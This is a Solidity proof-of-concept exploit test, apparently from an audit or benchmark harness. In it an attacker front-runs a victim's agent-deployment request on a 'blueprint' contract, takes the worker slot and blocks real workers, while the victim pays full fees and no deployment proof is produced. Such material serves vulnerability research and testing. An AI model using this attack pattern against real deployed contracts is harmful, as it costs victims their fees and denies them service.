// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_509_L07_r1 is ExhibitHarness {
    uint256 constant MAX_COST = 1000e18;
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    bytes4 constant SUBMIT_DEPLOYMENT_REQUEST = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        address worker1 = address(0x1111);
        address worker2 = address(0x2222);

        mockToken.mint(victim, MAX_COST * 2);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _configurePayment();

        uint256 balBefore = mockToken.balanceOf(victim);

        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        bytes32 reqA = blueprint.createAgentWithToken(
            bytes32(uint256(1)), "proposalA", address(0), "serverA", address(mockToken)
        );
        bytes32 reqB = blueprint.createAgentWithToken(
            bytes32(uint256(2)), "proposalB", address(0), "serverB", address(mockToken)
        );
        vm.stopPrank();

        bytes memory dataB = abi.encodeWithSelector(
            SUBMIT_DEPLOYMENT_REQUEST, bytes32(uint256(2)), reqB
        );
        vm.startPrank(worker1);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), dataB);
        vm.stopPrank();

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(bytes32(uint256(1)), reqA);

        bytes memory dataA = abi.encodeWithSelector(
            SUBMIT_DEPLOYMENT_REQUEST, bytes32(uint256(1)), reqA
        );
        vm.startPrank(worker2);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), dataA);
        vm.stopPrank();

        assertTrue(okBefore, "control pickup failed");
        assertFalse(okAfter, "attacker did not block fresh worker pickup");

        (, address deployWorker) = blueprint.requestDeploymentStatus(reqA);
        assertEq(deployWorker, attacker, "attacker not assigned");
        assertEq(bytes(blueprint.getDeploymentProof(reqA)).length, 0, "proof unexpectedly present");
        assertEq(balBefore - mockToken.balanceOf(victim), MAX_COST * 2, "max fees not paid");
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), MAX_COST);
        blueprint.setFeeCollectionWalletAddress(FEE_WALLET);
    }
}
